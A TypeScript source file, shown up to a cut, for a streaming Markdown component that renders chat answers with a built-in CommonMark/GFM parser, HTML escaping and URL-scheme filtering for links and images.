/**
 * Markdown — a model's answer, rendered as it streams.
 *
 *   Markdown({ children: answer })
 *
 * The subset chat answers use: paragraphs, headings, emphasis, strong,
 * strikethrough, inline code, fenced code (a CodeBlock with a copy button),
 * ordered, unordered and task lists, nested; blockquotes, links, images,
 * horizontal rules, GFM tables and line breaks.
 *
 * shadcn's Markdown wraps Vercel's Streamdown (Copyright 2023 Vercel, Inc.,
 * Apache License 2.0), which wraps a remark pipeline. nebula takes no
 * dependency, so the parser is here. The classes are Streamdown's, which is
 * what shadcn's demo shows, and fenced code goes through CodeBlock as shadcn's
 * `MarkdownCode` does.
 *
 * Nothing is ever parsed as HTML. The tree is built from aurora templates, so
 * every piece of text is escaped, and HTML written in the markdown is shown as
 * text. A link keeps its URL only when it is `http:`, `https:`, `mailto:` or
 * relative; an image only when it is `http:`, `https:` or relative. Anything
 * else (`javascript:`, `data:`…) renders as its text alone.
 *
 * Streaming. As Streamdown, the end of the text is read as if it were closed:
 * `**bold` is bold, `` `code `` is code, `[link](htt` is the link's text, an
 * open fence is a code block whose copy button waits for the closing fence. A
 * marker with nothing after it yet (`**`, `[`) is held back, so raw syntax
 * never flashes. `parseIncompleteMarkdown: false` turns this off.
 *
 * The text is cut into top-level blocks and each block is a keyed row: a block
 * whose source did not change keeps its nodes, so a reader's selection or a
 * copy button in it is not reset while the next block streams in. A code
 * block keeps its frame while its lines grow.
 *
 * NAMED DEVIATION — task list items drop the list bullet (`list-none`): the
 * checkbox is the marker, as on GitHub. Streamdown shows both.
 */

import {
	component,
	each,
	html,
	memo,
	type ReadSignal,
	type TemplateResult,
	untrack,
} from "@c9up/aurora";
import type { Child } from "../lib/children.js";
import { cn } from "../lib/cn.js";
import { type Reactive, read } from "../lib/props.js";
import {
	isExternalHref,
	safeImageSrc,
	safeLinkHref,
	underPrefix,
} from "../lib/url.js";
import {
	CodeBlock,
	CodeBlockActions,
	CodeBlockContent,
	CodeBlockCopyButton,
	CodeBlockHeader,
	CodeBlockTitle,
} from "./CodeBlock.js";

// ─── The tree ───────────────────────────────────────────────────────

export type MarkdownInline =
	| { type: "text"; value: string }
	| { type: "code"; value: string }
	| { type: "strong" | "emphasis" | "delete"; children: MarkdownInline[] }
	| {
			type: "link";
			/** `undefined` when the URL was refused, or not written yet. */
			href: string | undefined;
			title?: string;
			/** The text ended inside the link. */
			incomplete?: true;
			children: MarkdownInline[];
	  }
	| {
			type: "image";
			src: string | undefined;
			alt: string;
			title?: string;
			incomplete?: true;
	  }
	| { type: "break" };

export type MarkdownAlign = "left" | "center" | "right" | null;

export interface MarkdownListItem {
	/** Set on a task item: whether its box is ticked. */
	checked?: boolean;
	children: MarkdownBlock[];
}

export type MarkdownBlock =
	| { type: "paragraph"; text: string }
	| { type: "heading"; level: 1 | 2 | 3 | 4 | 5 | 6; text: string }
	| { type: "code"; language: string; code: string; complete: boolean }
	| {
			type: "list";
			ordered: boolean;
			start: number;
			loose: boolean;
			items: MarkdownListItem[];
	  }
	| { type: "blockquote"; children: MarkdownBlock[] }
	| { type: "thematicBreak" }
	| {
			type: "table";
			align: MarkdownAlign[];
			head: string[];
			rows: string[][];
	  };

type CodeNode = Extract<MarkdownBlock, { type: "code" }>;

/** Deeper quotes and lists are read as text: a parser that recurses must stop. */
const MAX_NESTING = 16;

// ─── Blocks ─────────────────────────────────────────────────────────

const FENCE = /^( {0,3})(`{3,}|~{3,})(.*)$/;
const ATX = /^ {0,3}(#{1,6})(?:[ \t]+(.*)|[ \t]*)$/;
const HR = /^ {0,3}(?:(?:\*[ \t]*){3,}|(?:-[ \t]*){3,}|(?:_[ \t]*){3,})$/;
const QUOTE = /^ {0,3}> ?/;
const LIST = /^( {0,3})([-+*]|\d{1,9}[.)])(?:([ \t]+)(.*))?$/;
const SETEXT = /^ {0,3}(=+|-+)[ \t]*$/;
const TABLE_DELIM =
	/^ {0,3}\|?[ \t]*:?-+:?[ \t]*(?:\|[ \t]*:?-+:?[ \t]*)*\|?[ \t]*$/;
const TASK = /^\[([ xX])\](?:[ \t]+|$)/;
/** A last line that may still become a list item or a rule. */
const UNDERLINE_SO_FAR = /^ {0,3}(?:-{1,2}|={1,2})[ \t]*$/;

interface Scanned {
	block: MarkdownBlock;
	/** The block's lines, `end` excluded. */
	start: number;
	end: number;
}

interface Fence {
	indent: number;
	char: string;
	length: number;
	info: string;
}

interface Marker {
	ordered: boolean;
	/** The bullet, or the ordered delimiter: a list goes on while it stays. */
	char: string;
	start: number;
	contentIndent: number;
	first: string;
	empty: boolean;
}

function isBlank(line: string): boolean {
	return line.trim() === "";
}

function indentOf(line: string): number {
	return line.length - line.trimStart().length;
}

/** Leading tabs as spaces, to the next multiple of four. */
function detab(line: string): string {
	if (!line.includes("\t")) return line;
	let out = "";
	let column = 0;
	for (let index = 0; index < line.length; index += 1) {
		const char = line[index];
		if (char === "\t") {
			const width = 4 - (column % 4);
			out += " ".repeat(width);
			column += width;
		} else if (char === " ") {
			out += " ";
			column += 1;
		} else {
			return out + line.slice(index);
		}
	}
	return out;
}

function toLines(text: string): string[] {
	return text.split(/\r\n?|\n/).map(detab);
}

function fenceStart(line: string): Fence | undefined {
	const match = FENCE.exec(line);
	if (match === null) return undefined;
	const marker = match[2] ?? "";
	const info = (match[3] ?? "").trim();
	const char = marker[0] ?? "`";
	// A backtick fence's info string has no backtick: "``` a ` b" is code.
	if (char === "`" && info.includes("`")) return undefined;
	return { indent: (match[1] ?? "").length, char, length: marker.length, info };
}

function closesFence(line: string, fence: Fence): boolean {
	const trimmed = line.trim();
	return (
		indentOf(line) < 4 &&
		trimmed.length >= fence.length &&
		[...trimmed].every((char) => char === fence.char)
	);
}

function listMarker(line: string): Marker | undefined {
	if (HR.test(line)) return undefined;
	const match = LIST.exec(line);
	if (match === null) return undefined;
	const indent = (match[1] ?? "").length;
	const marker = match[2] ?? "-";
	const gap = match[3] ?? "";
	const rest = match[4] ?? "";
	const ordered = marker.length > 1 || /\d/.test(marker);
	const empty = rest.trim() === "";
	const base = indent + marker.length;
	let contentIndent = base + gap.length;
	let first = rest;
	if (empty) {
		contentIndent = base + 1;
		first = "";
	} else if (gap.length > 4) {
		// Five spaces or more: one is the gap, the rest is indented code.
		contentIndent = base + 1;
		first = " ".repeat(gap.length - 1) + rest;
	}
	return {
		ordered,
		char: ordered ? marker.slice(-1) : marker,
		start: ordered ? Number.parseInt(marker, 10) : 1,
		contentIndent,
		first,
		empty,
	};
}

/** Whether the line starts a block that ends a paragraph. */
function interrupts(line: string): boolean {
	if (
		fenceStart(line) !== undefined ||
		ATX.test(line) ||
		HR.test(line) ||
		QUOTE.test(line)
	) {
		return true;
	}
	const marker = listMarker(line);
	return (
		marker !== undefined &&
		!marker.empty &&
		(!marker.ordered || marker.start === 1)
	);
}

/** The cells of a table row, split on the pipes no backslash escapes. */
function splitRow(line: string): string[] {
	let text = line.trim();
	if (text.startsWith("|")) text = text.slice(1);
	if (text.endsWith("|") && !text.endsWith("\\|")) text = text.slice(0, -1);
	const cells: string[] = [];
	let cell = "";
	for (let index = 0; index < text.length; index += 1) {
		const char = text[index];
		if (char === "\\" && text[index + 1] === "|") {
			cell += "\\|";
			index += 1;
		} else if (char === "|") {
			cells.push(cell.trim());
			cell = "";
		} else {
			cell += char;
		}
	}
	cells.push(cell.trim());
	return cells;
}

function startsTable(lines: readonly string[], at: number): boolean {
	const head = lines[at];
	const delim = lines[at + 1];
	return (
		head !== undefined &&
		delim !== undefined &&
		head.includes("|") &&
		delim.includes("|") &&
		TABLE_DELIM.test(delim) &&
		splitRow(head).length === splitRow(delim).length
	);
}

function alignOf(cell: string): MarkdownAlign {
	const left = cell.startsWith(":");
	const right = cell.endsWith(":");
	if (left && right) return "center";
	if (right) return "right";
	return left ? "left" : null;
}

/** Whether the lines leave a fence open, so a lazy line cannot join them. */
function inOpenFence(lines: readonly string[]): boolean {
	let open: Fence | undefined;
	for (const line of lines) {
		if (open === undefined) open = fenceStart(line);
		else if (closesFence(line, open)) open = undefined;
	}
	return open !== undefined;
}

function scan(lines: readonly string[], depth: number): Scanned[] {
	const out: Scanned[] = [];
	const count = lines.length;
	let index = 0;
	while (index < count) {
		const line = lines[index] ?? "";
		if (isBlank(line)) {
			index += 1;
			continue;
		}
		const start = index;

		const fence = fenceStart(line);
		if (fence !== undefined) {
			const body: string[] = [];
			let next = index + 1;
			let complete = false;
			for (; next < count; next += 1) {
				const inner = lines[next] ?? "";
				if (closesFence(inner, fence)) {
					complete = true;
					break;
				}
				body.push(inner.slice(Math.min(fence.indent, indentOf(inner))));
			}
			const end = complete ? next + 1 : next;
			out.push({
				block: {
					type: "code",
					language: fence.info.split(/\s+/)[0] ?? "",
					code: body.join("\n"),
					complete,
				},
				start,
				end,
			});
			index = end;
			continue;
		}

		if (indentOf(line) >= 4) {
			let end = index;
			let next = index;
			while (next < count) {
				const inner = lines[next] ?? "";
				if (isBlank(inner)) {
					next += 1;
				} else if (indentOf(inner) >= 4) {
					next += 1;
					end = next;
				} else {
					break;
				}
			}
			const code = lines
				.slice(index, end)
				.map((inner) => inner.slice(Math.min(4, indentOf(inner))))
				.join("\n");
			out.push({
				block: { type: "code", language: "", code, complete: true },
				start,
				end,
			});
			index = end;
			continue;
		}

		const atx = ATX.exec(line);
		if (atx !== null) {
			const hashes = (atx[1] ?? "#").length;
			const level =
				hashes === 1
					? 1
					: hashes === 2
						? 2
						: hashes === 3
							? 3
							: hashes === 4
								? 4
								: hashes === 5
									? 5
									: 6;
			const text = (atx[2] ?? "").replace(/(?:^|[ \t]+)#+[ \t]*$/, "").trim();
			out.push({
				block: { type: "heading", level, text },
				start,
				end: index + 1,
			});
			index += 1;
			continue;
		}

		if (HR.test(line)) {
			out.push({ block: { type: "thematicBreak" }, start, end: index + 1 });
			index += 1;
			continue;
		}

		if (depth < MAX_NESTING && QUOTE.test(line)) {
			const inner: string[] = [];
			let next = index;
			while (next < count) {
				const current = lines[next] ?? "";
				const quote = QUOTE.exec(current);
				if (quote !== null) {
					inner.push(current.slice(quote[0].length));
					next += 1;
					continue;
				}
				const previous = inner[inner.length - 1];
				// A paragraph inside the quote goes on through a line with no `>`.
				if (
					isBlank(current) ||
					previous === undefined ||
					isBlank(previous) ||
					interrupts(current) ||
					inOpenFence(inner)
				) {
					break;
				}
				inner.push(current);
				next += 1;
			}
			out.push({
				block: {
					type: "blockquote",
					children: scan(inner, depth + 1).map((entry) => entry.block),
				},
				start,
				end: next,
			});
			index = next;
			continue;
		}

		const first = depth < MAX_NESTING ? listMarker(line) : undefined;
		if (first !== undefined) {
			const items: MarkdownListItem[] = [];
			let loose = false;
			let gapBefore = false;
			let next = index;
			let end = index;
			while (next < count) {
				const marker = listMarker(lines[next] ?? "");
				if (
					marker === undefined ||
					marker.ordered !== first.ordered ||
					marker.char !== first.char
				) {
					break;
				}
				if (items.length > 0 && gapBefore) loose = true;
				const body = [marker.first];
				let at = next + 1;
				while (at < count) {
					const current = lines[at] ?? "";
					if (isBlank(current)) {
						body.push("");
						at += 1;
						continue;
					}
					if (indentOf(current) >= marker.contentIndent) {
						body.push(current.slice(marker.contentIndent));
						at += 1;
						continue;
					}
					const previous = body[body.length - 1];
					// A paragraph in the item goes on through a line that is not indented.
					if (
						previous !== undefined &&
						!isBlank(previous) &&
						!interrupts(current) &&
						listMarker(current) === undefined &&
						!inOpenFence(body)
					) {
						body.push(current.trimStart());
						at += 1;
						continue;
					}
					break;
				}
				let trailing = 0;
				while (body.length > 1 && isBlank(body[body.length - 1] ?? "")) {
					body.pop();
					trailing += 1;
				}
				gapBefore = trailing > 0;
				end = at - trailing;

				let checked: boolean | undefined;
				const task = TASK.exec(body[0] ?? "");
				if (task !== null) {
					checked = task[1] !== " ";
					body[0] = (body[0] ?? "").slice(task[0].length);
				}
				const children = scan(body, depth + 1);
				for (let child = 1; child < children.length; child += 1) {
					const before = children[child - 1];
					const current = children[child];
					// A blank line between two blocks of an item makes the list loose.
					if (
						before !== undefined &&
						current !== undefined &&
						current.start > before.end
					) {
						loose = true;
					}
				}
				items.push({
					...(checked === undefined ? {} : { checked }),
					children: children.map((entry) => entry.block),
				});
				next = at;
			}
			out.push({
				block: {
					type: "list",
					ordered: first.ordered,
					start: first.start,
					loose,
					items,
				},
				start,
				end,
			});
			index = next;
			continue;
		}

		if (startsTable(lines, index)) {
			const head = splitRow(line);
			const align = splitRow(lines[index + 1] ?? "").map(alignOf);
			const rows: string[][] = [];
			let next = index + 2;
			while (next < count) {
				const current = lines[next] ?? "";
				if (isBlank(current) || interrupts(current)) break;
				const cells = splitRow(current);
				rows.push(head.map((_, column) => cells[column] ?? ""));
				next += 1;
			}
			out.push({
				block: { type: "table", align, head, rows },
				start,
				end: next,
			});
			index = next;
			continue;
		}

		const paragraph = [line.trimStart()];
		let next = index + 1;
		let level: 1 | 2 | undefined;
		while (next < count) {
			const current = lines[next] ?? "";
			if (isBlank(current)) break;
			const underline = SETEXT.exec(current);
			if (underline !== null) {
				level = (underline[1] ?? "=").startsWith("=") ? 1 : 2;
				next += 1;
				break;
			}
			if (interrupts(current) || startsTable(lines, next)) break;
			paragraph.push(current.trimStart());
			next += 1;
		}
		const text = paragraph.join("\n").replace(/[ \t]+$/, "");
		out.push({
			block:
				level === undefined
					? { type: "paragraph", text }
					: { type: "heading", level, text },
			start,
			end: next,
		});
		index = next;
	}
	return out;
}

/** The blocks of a markdown text. Inline content stays as written. */
export function parseMarkdown(text: string): MarkdownBlock[] {
	return scan(toLines(text), 0).map((entry) => entry.block);
}

// ─── Inline content ─────────────────────────────────────────────────

const ASCII_PUNCTUATION = /[!-/:-@[-`{-~]/;
const PUNCTUATION = /[\p{P}\p{S}]/u;
const WHITESPACE = /\s/u;
const WORD = /[\p{L}\p{N}]/u;
const ENTITY =
	/^&(?:#(\d{1,7})|#[xX]([0-9a-fA-F]{1,6})|([a-zA-Z][a-zA-Z0-9]{1,31}));/;
const NAMED_ENTITIES: Readonly<Record<string, string>> = {
	amp: "&",
	lt: "<",
	gt: ">",
	quot: '"',
	apos: "'",
	nbsp: " ",
	copy: "©",
	reg: "®",
	trade: "™",
	hellip: "…",
	mdash: "—",
	ndash: "–",
	lsquo: "‘",
	rsquo: "’",
	ldquo: "“",
	rdquo: "”",
	laquo: "«",
	raquo: "»",
	times: "×",
	divide: "÷",
	deg: "°",
	euro: "€",
	middot: "·",
	bull: "•",
};
const AUTOLINK = /^<([a-zA-Z][a-zA-Z0-9+.-]{1,31}:[^\s<>]*)>/;
const EMAIL_AUTOLINK =
	/^<([a-zA-Z0-9.!#$%&'*+/=?^_`{|}~-]+@[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?(?:\.[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?)*)>/;
const BARE_URL = /^(?:https?:\/\/|www\.)[^\s<]+/i;

function isSpace(char: string): boolean {
	return WHITESPACE.test(char);
}

function isPunctuation(char: string): boolean {
	return PUNCTUATION.test(char);
}

function decodeEntity(match: RegExpExecArray): string | undefined {
	const [, decimal, hex, name] = match;
	if (name !== undefined) return NAMED_ENTITIES[name];
	const code = Number.parseInt(
		decimal ?? hex ?? "0",
		decimal === undefined ? 16 : 10,
	);
	if (code === 0 || code > 0x10ffff || (code >= 0xd800 && code <= 0xdfff)) {
		return "�";
	}
	return String.fromCodePoint(code);
}

/** A link destination as written: escapes and entities resolved. */
function unescapeUrl(raw: string): string {
	let out = "";
	for (let index = 0; index < raw.length; index += 1) {
		const char = raw[index] ?? "";
		const next = raw[index + 1] ?? "";
		if (char === "\\" && ASCII_PUNCTUATION.test(next)) {
			out += next;
			index += 1;
			continue;
		}
		if (char === "&") {
			const entity = ENTITY.exec(raw.slice(index));
			const decoded = entity === null ? undefined : decodeEntity(entity);
			if (entity !== null && decoded !== undefined) {
				out += decoded;
				index += entity[0].length - 1;
				continue;
			}
		}
		out += char;
	}
	return out;
}

function runLength(text: string, at: number, char: string): number {
	let end = at;
	while (text[end] === char) end += 1;
	return end - at;
}

/** A code span's content: newlines as spaces, one padding space dropped. */
function codeContent(raw: string): string {
	const value = raw.replace(/\n/g, " ");
	return value.length > 1 &&
		value.startsWith(" ") &&
		value.endsWith(" ") &&
		value.trim() !== ""
		? value.slice(1, -1)
		: value;
}

interface Delimiter {
	char: string;
	count: number;
	/** The run's length as written, for the rule of three. */
	written: number;
	canOpen: boolean;
	canClose: boolean;
	/** A letter or digit is right before it. */
	afterWord: boolean;
	/** Nothing but whitespace follows it. */
	atEnd: boolean;
	cell: Cell;
	prev: Delimiter | null;
	next: Delimiter | null;
}

interface Cell {
	value: MarkdownInline | undefined;
	delimiter: Delimiter | undefined;
	prev: Cell | null;
	next: Cell | null;
}

/**
 * The cells of a run of inline content, as a linked list: matching emphasis
 * wraps a range in place, which an array would shift on each match.
 */
class Cells {
	first: Cell | null = null;
	last: Cell | null = null;

	push(value: MarkdownInline | undefined, delimiter?: Delimiter): Cell {
		const cell: Cell = { value, delimiter, prev: this.last, next: null };
		if (this.last === null) this.first = cell;
		else this.last.next = cell;
		this.last = cell;
		return cell;
	}

	remove(cell: Cell): void {
		if (cell.prev === null) this.first = cell.next;
		else cell.prev.next = cell.next;
		if (cell.next === null) this.last = cell.prev;
		else cell.next.prev = cell.prev;
	}

	/** Replaces the cells strictly between `from` and `to` (`null`: the end) with one. */
	wrap(
		from: Cell,
		to: Cell | null,
		make: (children: MarkdownInline[]) => MarkdownInline,
	): void {
		const children: MarkdownInline[] = [];
		let cell = from.next;
		while (cell !== null && cell !== to) {
			const value = contentOf(cell);
			if (value !== undefined) children.push(value);
			cell = cell.next;
		}
		const wrapper: Cell = {
			value: make(merge(children)),
			delimiter: undefined,
			prev: from,
			next: to,
		};
		from.next = wrapper;
		if (to === null) this.last = wrapper;
		else to.prev = wrapper;
	}

	values(): MarkdownInline[] {
		const out: MarkdownInline[] = [];
		let cell = this.first;
		while (cell !== null) {
			const value = contentOf(cell);
			if (value !== undefined) out.push(value);
			cell = cell.next;
		}
		return merge(out);
	}
}

/** A cell's content. A delimiter left unmatched is its characters. */
function contentOf(cell: Cell): MarkdownInline | undefined {
	if (cell.delimiter === undefined) return cell.value;
	const { char, count } = cell.delimiter;
	return count > 0 ? { type: "text", value: char.repeat(count) } : undefined;
}

function merge(nodes: MarkdownInline[]): MarkdownInline[] {
	const out: MarkdownInline[] = [];
	for (const node of nodes) {
		const previous = out[out.length - 1];
		if (node.type === "text" && previous?.type === "text") {
			out[out.length - 1] = {
				type: "text",
				value: previous.value + node.value,
			};
		} else if (node.type !== "text" || node.value !== "") {
			out.push(node);
		}
	}
	return out;
}

function textOf(nodes: readonly MarkdownInline[]): string {
	let out = "";
	for (const node of nodes) {
		if (node.type === "text" || node.type === "code") out += node.value;
		else if (node.type === "image") out += node.alt;
		else if (node.type === "break") out += " ";
		else out += textOf(node.children);
	}
	return out;
}

interface Target {
	href: string;
	title: string | undefined;
	end: number;
}

/**
 * How deep the parentheses of a link destination may nest, as micromark's
 * `linkResourceDestinationBalanceMax`. CommonMark lets a parser limit it; the
 * limit is what keeps a run of unclosed `[a](` linear: without it, every `[`
 * scans its destination to the end of the text.
 */
const MAX_DESTINATION_DEPTH = 32;

/**
 * The `(destination "title")` of a link, from just after its `(`. `"open"`
 * when the text ends inside it.
 */
function linkTarget(text: string, from: number): Target | "open" | undefined {
	const length = text.length;
	let at = from;
	while (
		at < length &&
		(text[at] === " " || text[at] === "\t" || text[at] === "\n")
	)
		at += 1;
	if (at >= length) return "open";
	let href: string;
	if (text[at] === "<") {
		const close = text.indexOf(">", at + 1);
		const newline = text.indexOf("\n", at + 1);
		if (close === -1) return newline === -1 ? "open" : undefined;
		if (newline !== -1 && newline < close) return undefined;
		href = text.slice(at + 1, close);
		at = close + 1;
	} else {
		const start = at;
		let depth = 0;
		while (at < length) {
			const char = text[at] ?? "";
			if (char === "\\" && ASCII_PUNCTUATION.test(text[at + 1] ?? "")) {
				at += 2;
			} else if (char === "(") {
				if (depth === MAX_DESTINATION_DEPTH) return undefined;
				depth += 1;
				at += 1;
			} else if (char === ")") {
				if (depth === 0) break;
				depth -= 1;
				at += 1;
			} else if (isSpace(char) || char < " ") {
				break;
			} else {
				at += 1;
			}
		}
		if (at >= length) return "open";
		href = text.slice(start, at);
	}
	while (
		at < length &&
		(text[at] === " " || text[at] === "\t" || text[at] === "\n")
	)
		at += 1;
	if (at >= length) return "open";
	let title: string | undefined;
	const quote = text[at];
	if (quote === '"' || quote === "'" || quote === "(") {
		const closer = quote === "(" ? ")" : quote;
		let end = at + 1;
		while (end < length && text[end] !== closer) {
			// A `(title)` holds a `(` only escaped (CommonMark), so a run of
			// `[a](x (` stops at the next opener instead of the end of the text.
			if (quote === "(" && text[end] === "(") return undefined;
			end += text[end] === "\\" ? 2 : 1;
		}
		if (end >= length) return "open";
		title = unescapeUrl(text.slice(at + 1, end));
		at = end + 1;
		while (
			at < length &&
			(text[at] === " " || text[at] === "\t" || text[at] === "\n")
		)
			at += 1;
		if (at >= length) return "open";
	}
	if (text[at] !== ")") return undefined;
	return { href: unescapeUrl(href), title, end: at + 1 };
}

/** The backtick runs of a text, by length, so a code span finds its closer. */
function backtickRuns(text: string): Map<number, number[]> {
	const runs = new Map<number, number[]>();
	let at = 0;
	while (at < text.length) {
		if (text[at] !== "`") {
			at += 1;
			continue;
		}
		const length = runLength(text, at, "`");
		const list = runs.get(length);
		if (list === undefined) runs.set(length, [at]);
		else list.push(at);
		at += length;
	}
	return runs;
}

function closingRun(
	runs: Map<number, number[]>,
	length: number,
	from: number,
): number {
	for (const at of runs.get(length) ?? []) if (at >= from) return at;
	return -1;
}

/**
 * Each `[` with the `]` that closes it, skipping escapes and code spans: a
 * `]` inside backticks closes nothing.
 */
function bracketPairs(
	text: string,
	runs: Map<number, number[]>,
): Map<number, number> {
	const pairs = new Map<number, number>();
	const open: number[] = [];
	let at = 0;
	while (at < text.length) {
		const char = text[at];
		if (char === "\\") {
			at += 2;
		} else if (char === "`") {
			const length = runLength(text, at, "`");
			const close = closingRun(runs, length, at + length);
			at = close === -1 ? at + length : close + length;
		} else if (char === "[") {
			open.push(at);
			at += 1;
		} else if (char === "]") {
			const start = open.pop();
			if (start !== undefined) pairs.set(start, at);
			at += 1;
		} else {
			at += 1;
		}
	}
	return pairs;
}

/** Where a bare URL ends: trailing punctuation and unbalanced `)` are not part of it. */
function trimBareUrl(url: string): string {
	let value = url;
	for (;;) {
		const trimmed = value.replace(/[?!.,:*_~'";]+$/, "");
		if (trimmed.endsWith(")")) {
			const opens = trimmed.split("(").length - 1;
			const closes = trimmed.split(")").length - 1;
			if (closes > opens) {
				value = trimmed.slice(0, -1);
				continue;
			}
		}
		return trimmed;
	}
}

/**
 * The inline content of a block. With `incomplete`, the text is the end of a
 * stream: what is left open at its end is read as closed.
 */
export function parseMarkdownInline(
	text: string,
	options: { incomplete?: boolean } = {},
): MarkdownInline[] {
	return inline(text, options.incomplete === true, 0);
}

function inline(
	text: string,
	incomplete: boolean,
	depth: number,
): MarkdownInline[] {
	const cells = new Cells();
	const runs = backtickRuns(text);
	const pairs = bracketPairs(text, runs);
	const length = text.length;
	let lastSolid = length - 1;
	while (lastSolid >= 0 && isSpace(text[lastSolid] ?? "")) lastSolid -= 1;
	let firstDelimiter: Delimiter | null = null;
	let lastDelimiter: Delimiter | null = null;
	let buffer = "";
	const flush = (): void => {
		if (buffer !== "") cells.push({ type: "text", value: buffer });
		buffer = "";
	};
	const push = (node: MarkdownInline): void => {
		flush();
		cells.push(node);
	};

	/** A link or an image from the `[` at `open`, or `undefined` when it is text. */
	const bracketed = (
		open: number,
		image: boolean,
	): { node: MarkdownInline; end: number } | undefined => {
		if (depth >= MAX_NESTING) return undefined;
		const close = pairs.get(open);
		const make = (
			label: string,
			target: Target | undefined,
		): MarkdownInline => {
			const children = inline(
				label,
				incomplete && target === undefined,
				depth + 1,
			);
			if (image) {
				return target === undefined
					? {
							type: "image",
							src: undefined,
							alt: textOf(children),
							incomplete: true,
						}
					: {
							type: "image",
							src: safeImageSrc(target.href),
							alt: textOf(children),
							...(target.title === undefined ? {} : { title: target.title }),
						};
			}
			return target === undefined
				? { type: "link", href: undefined, incomplete: true, children }
				: {
						type: "link",
						href: safeLinkHref(target.href),
						...(target.title === undefined ? {} : { title: target.title }),
						children,
					};
		};
		if (close === undefined) {
			if (!incomplete) return undefined;
			const label = text.slice(open + 1);
			// Nothing written after the `[` yet: held back.
			if (label.trim() === "")
				return { node: { type: "text", value: "" }, end: length };
			return { node: make(label, undefined), end: length };
		}
		if (text[close + 1] !== "(") return undefined;
		const target = linkTarget(text, close + 2);
		if (target === undefined) return undefined;
		const label = text.slice(open + 1, close);
		if (target === "open") {
			return incomplete
				? { node: make(label, undefined), end: length }
				: undefined;
		}
		return { node: make(label, target), end: target.end };
	};

	let at = 0;
	while (at < length) {
		const char = text[at] ?? "";
		const next = text[at + 1] ?? "";

		if (char === "\\") {
			if (next === "\n") {
				push({ type: "break" });
				at += 2;
				while (text[at] === " ") at += 1;
			} else if (ASCII_PUNCTUATION.test(next) && next !== "") {
				buffer += next;
				at += 2;
			} else {
				buffer += char;
				at += 1;
			}
			continue;
		}

		if (char === "\n") {
			if (/ {2,}$/.test(buffer)) {
				buffer = buffer.replace(/ +$/, "");
				push({ type: "break" });
			} else {
				buffer = `${buffer.replace(/ +$/, "")}\n`;
			}
			at += 1;
			while (text[at] === " ") at += 1;
			continue;
		}

		if (char === "&") {
			const entity = ENTITY.exec(text.slice(at, at + 40));
			const decoded = entity === null ? undefined : decodeEntity(entity);
			if (entity !== null && decoded !== undefined) {
				buffer += decoded;
				at += entity[0].length;
			} else {
				buffer += char;
				at += 1;
			}
			continue;
		}

		if (char === "`") {
			const run = runLength(text, at, "`");
			const close = closingRun(runs, run, at + run);
			if (close !== -1) {
				push({ type: "code", value: codeContent(text.slice(at + run, close)) });
				at = close + run;
			} else if (incomplete) {
				const rest = text.slice(at + run);
				if (rest.trim() !== "")
					push({ type: "code", value: codeContent(rest) });
				at = length;
			} else {
				buffer += "`".repeat(run);
				at += run;
			}
			continue;
		}

		if (char === "[" || (char === "!" && next === "[")) {
			const image = char === "!";
			const found = bracketed(image ? at + 1 : at, image);
			if (found !== undefined) {
				push(found.node);
				at = found.end;
			} else {
				buffer += image ? "![" : "[";
				at += image ? 2 : 1;
			}
			continue;
		}

		if (char === "<") {
			const rest = text.slice(at, at + 2048);
			const url = AUTOLINK.exec(rest);
			const email = url === null ? EMAIL_AUTOLINK.exec(rest) : null;
			const matched = url ?? email;
			const target = matched?.[1];
			const href =
				target === undefined
					? undefined
					: safeLinkHref(email === null ? target : `mailto:${target}`);
			if (matched !== null && target !== undefined && href !== undefined) {
				push({
					type: "link",
					href,
					children: [{ type: "text", value: target }],
				});
				at += matched[0].length;
			} else {
				// HTML is text here: shown, never parsed.
				buffer += char;
				at += 1;
			}
			continue;
		}

		if (
			(char === "h" || char === "H" || char === "w" || char === "W") &&
			depth === 0
		) {
			const before = text[at - 1] ?? " ";
			if (isSpace(before) || "*_~(".includes(before)) {
				const bare = BARE_URL.exec(text.slice(at, at + 2048));
				const url = bare === null ? "" : trimBareUrl(bare[0]);
				const href = safeLinkHref(/^www\./i.test(url) ? `http://${url}` : url);
				if (url.length > 4 && href !== undefined) {
					push({
						type: "link",
						href,
						children: [{ type: "text", value: url }],
					});
					at += url.length;
					continue;
				}
			}
		}

		if (char === "*" || char === "_" || char === "~") {
			const run = runLength(text, at, char);
			if (char === "~" && run !== 2) {
				buffer += char.repeat(run);
				at += run;
				continue;
			}
			const before = text[at - 1] ?? " ";
			const after = text[at + run] ?? " ";
			const left =
				!isSpace(after) &&
				(!isPunctuation(after) || isSpace(before) || isPunctuation(before));
			const right =
				!isSpace(before) &&
				(!isPunctuation(before) || isSpace(after) || isPunctuation(after));
			const underscore = char === "_";
			flush();
			const delimiter: Delimiter = {
				char,
				count: run,
				written: run,
				canOpen: underscore ? left && (!right || isPunctuation(before)) : left,
				canClose: underscore ? right && (!left || isPunctuation(after)) : right,
				afterWord: WORD.test(before),
				atEnd: at + run > lastSolid,
				// Set right below, once the cell exists.
				cell: {
					value: undefined,
					delimiter: undefined,
					prev: null,
					next: null,
				},
				prev: lastDelimiter,
				next: null,
			};
			delimiter.cell = cells.push(undefined, delimiter);
			if (lastDelimiter === null) firstDelimiter = delimiter;
			else lastDelimiter.next = delimiter;
			lastDelimiter = delimiter;
			at += run;
			continue;
		}

		buffer += char;
		at += 1;
	}
	flush();

	const unlink = (delimiter: Delimiter): void => {
		if (delimiter.prev === null) firstDelimiter = delimiter.next;
		else delimiter.prev.next = delimiter.next;
		if (delimiter.next === null) lastDelimiter = delimiter.prev;
		else delimiter.next.prev = delimiter.prev;
	};

	// CommonMark's "process emphasis", with its openers_bottom table so a run
	// of unmatched closers does not make the search quadratic.
	const bottoms = new Map<string, Delimiter | null>();
	let closer = firstDelimiter;
	while (closer !== null) {
		if (!closer.canClose) {
			closer = closer.next;
			continue;
		}
		const key = `${closer.char}${closer.canOpen ? 1 : 0}${closer.written % 3}`;
		const bottom = bottoms.get(key) ?? null;
		let opener = closer.prev;
		while (opener !== null && opener !== bottom) {
			if (opener.char === closer.char && opener.canOpen && opener.count > 0) {
				if (closer.char === "~") break;
				const odd =
					(opener.canClose || closer.canOpen) &&
					(opener.written + closer.written) % 3 === 0 &&
					!(opener.written % 3 === 0 && closer.written % 3 === 0);
				if (!odd) break;
			}
			opener = opener.prev;
		}
		if (opener === null || opener === bottom) {
			bottoms.set(key, closer.prev);
			const after: Delimiter | null = closer.next;
			if (!closer.canOpen) unlink(closer);
			closer = after;
			continue;
		}
		const use =
